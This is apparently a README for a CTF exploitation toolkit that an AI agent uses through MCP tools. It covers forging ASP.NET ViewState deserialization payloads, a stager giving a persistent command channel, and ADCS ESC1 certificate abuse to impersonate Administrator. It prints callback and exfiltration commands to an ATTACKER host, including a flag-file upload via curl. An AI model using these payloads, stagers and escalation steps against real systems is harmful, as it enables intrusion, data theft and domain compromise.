# CTF Toolkit (ctf-toolkit)

Local exploitation toolchain installed at `/opt/ctf-toolkit` and exposed through
new `ctf-hunter` MCP tools. It closes the gaps found during the Rubber Stamp
solve: .NET gadget generation, ViewState forging, callback listeners, stagers,
ADCS wrappers and command evidence.

## Toolchain

| Tool | Path | Purpose |
| --- | --- | --- |
| `ysoserial.net` | `/opt/ctf-toolkit/bin/ysoserial.net` | .NET deserialization payloads (mono wrapper) |
| `ds-gadget` | `/opt/ctf-toolkit/bin/ds-gadget` | Metasploit pure-Ruby gadget generator (TypeConfuseDelegate, LosFormatter) |
| `viewstate` | `/opt/ctf-toolkit/bin/viewstate` | ASP.NET ViewState decrypt/validate/forge |
| `ctf-exec` | `/opt/ctf-toolkit/bin/ctf-exec` | command evidence logger (JSON + SHA-256) |
| `Rubeus.exe` | `/opt/ctf-toolkit/windows-tools/Rubeus.exe` | Kerberos abuse (`tgtdeleg`, `asktgt`) |
| `Certify.exe` | `/opt/ctf-toolkit/windows-tools/Certify.exe` | ADCS enumeration/request |
| `certipy` | system | ADCS ESC1 request/auth |
| `impacket-*` | system | `ticketConverter`, `wmiexec`, `psexec`, `smbserver` |

`viewgen` and `AspDotNetWrapper` are intentionally not installed: the
`viewstate` tool implements the same purpose-key derive/decrypt/forge flow
without a Windows dependency, and `ysoserial.net` covers forms-auth/session
token payloads.

Bootstrap (idempotent): `/opt/ctf-toolkit/bootstrap.sh`
Health check: `/opt/ctf-toolkit/verify.sh`
Network diagnosis: `/usr/local/bin/ctf-net-check`
IPv4-first download: `/usr/local/bin/ctf-fetch URL OUT`

## ASP.NET ViewState

The tool implements .NET Framework 4.5+ protection:

* SP800-108 counter-mode KDF (HMAC-SHA512)
* primary purpose `WebForms.HiddenFieldPageStatePersister.ClientState`
* specific purposes `TemplateSourceDirectory: /DIR` and `Type: DIR_PAGE_ASPX`
* AES-CBC/PKCS7 with a prefixed IV
* HMAC-SHA1/256/384/512 over `IV||ciphertext` (encrypted) or
  `data||generator||userkey` (unencrypted)

Decrypt and validate a captured ViewState:

```bash
viewstate decrypt \
  --viewstate-file live.b64 \
  --validation-key VALIDATION_KEY_HEX \
  --decryption-key DECRYPTION_KEY_HEX \
  --path /legacy/RequestStatus.aspx \
  --apppath / \
  --generator 0CA456E0
```

Forge a TypeConfuseDelegate payload and optionally POST it:

```bash
viewstate forge \
  --command 'curl http://ATTACKER:8080/ping' \
  --validation-key VALIDATION_KEY_HEX \
  --decryption-key DECRYPTION_KEY_HEX \
  --path /legacy/RequestStatus.aspx \
  --apppath / \
  --generator 0CA456E0 \
  --out payload.b64 \
  --post 'http://TARGET/legacy/RequestStatus.aspx?debug=true&id=2'
```

Use `--gadget-file` to wrap an existing LosFormatter blob, `--no-encrypt` for
MAC-only targets, and `--purposes` to override the derived purpose strings.
`--force` decrypts even when the MAC does not match (debugging only).

## Callback listeners and stagers

Start an HTTP listener (captures every request body, hashes artifacts, extracts
flags):

```text
listener_start(port=8080, challenge_id="ch_...", tls=false)
```

Then use it for exfiltration:

```text
curl --data-binary @C:\path\flag.txt http://ATTACKER:8080/up/flag
listener_events(port=8080, challenge_id="ch_...", capture_flags=true)
```

Windows tools are served automatically at `http://ATTACKER:8080/tools/`.

Persistent command channel:

```text
stager_create(port=8080, shell="cmd", public_host="ATTACKER")
stager_queue(port=8080, session_id="...", command="whoami")
stager_output(port=8080, session_id="...")
```

The stager script is CRLF-safe for `cmd.exe` and polls every few seconds.
PowerShell and bash templates are also available.

SMB and DNS listeners:

```text
smb_start(port=445, challenge_id="ch_...")      # UNC: \\ATTACKER\share
dns_start(port=53, challenge_id="ch_...")       # logs qnames for OOB exfil
```

## ADCS ESC1

Enumerate first:

```text
adcs_find(username="svc@DOMAIN.LOCAL", password="PASSWORD", dc_ip="DC_IP")
```

Use a Kerberos ccache from `Rubeus tgtdeleg` (no password needed):

```text
kerberos_to_ccache(kirbi="/path/ticket.kirbi")
adcs_request(username="svc@DOMAIN.LOCAL", ccache="/path/ticket.ccache",
             target="CAHOST.DOMAIN.LOCAL", dc_ip="DC_IP",
             ca="CA-NAME", template="TEMPLATE", upn="Administrator@DOMAIN.LOCAL")
adcs_auth(pfx="administrator.pfx", dc_ip="DC_IP", domain="DOMAIN.LOCAL")
```

If `certreq -new` on the host fails with `0x80070002`, the app-pool profile is
not loaded; use the tgtdeleg + Certipy path instead.

## Evidence logging

```bash
ctf-exec --workspace /path/to/challenge --label recon -- nmap -sV TARGET
ctf-exec --workspace /path/to/challenge -- curl -s http://TARGET/
```

Each run stores `evidence/cmd-<timestamp>.{json,out,err}` with the command,
cwd, exit code, timestamps, byte counts and SHA-256 hashes, and appends
`evidence/evidence.jsonl`. The MCP `evidence_log` tool stores the same data as
a challenge finding.

## Network resilience

`/etc/gai.conf` now prefers IPv4 (`precedence ::ffff:0:0/96 100`), APT forces
IPv4, and pip uses longer timeouts/retries. `ctf-fetch` resolves common hosts'
IPv4 addresses and retries with `--resolve` when DNS returns IPv6-only or is
slow. Use it for all GitHub/PyPI downloads.

## Restart

The new MCP tools are loaded when the `ctf-hunter` server starts. Restart the
OpenCode session (or the ctf-hunter MCP process) after pulling these changes.
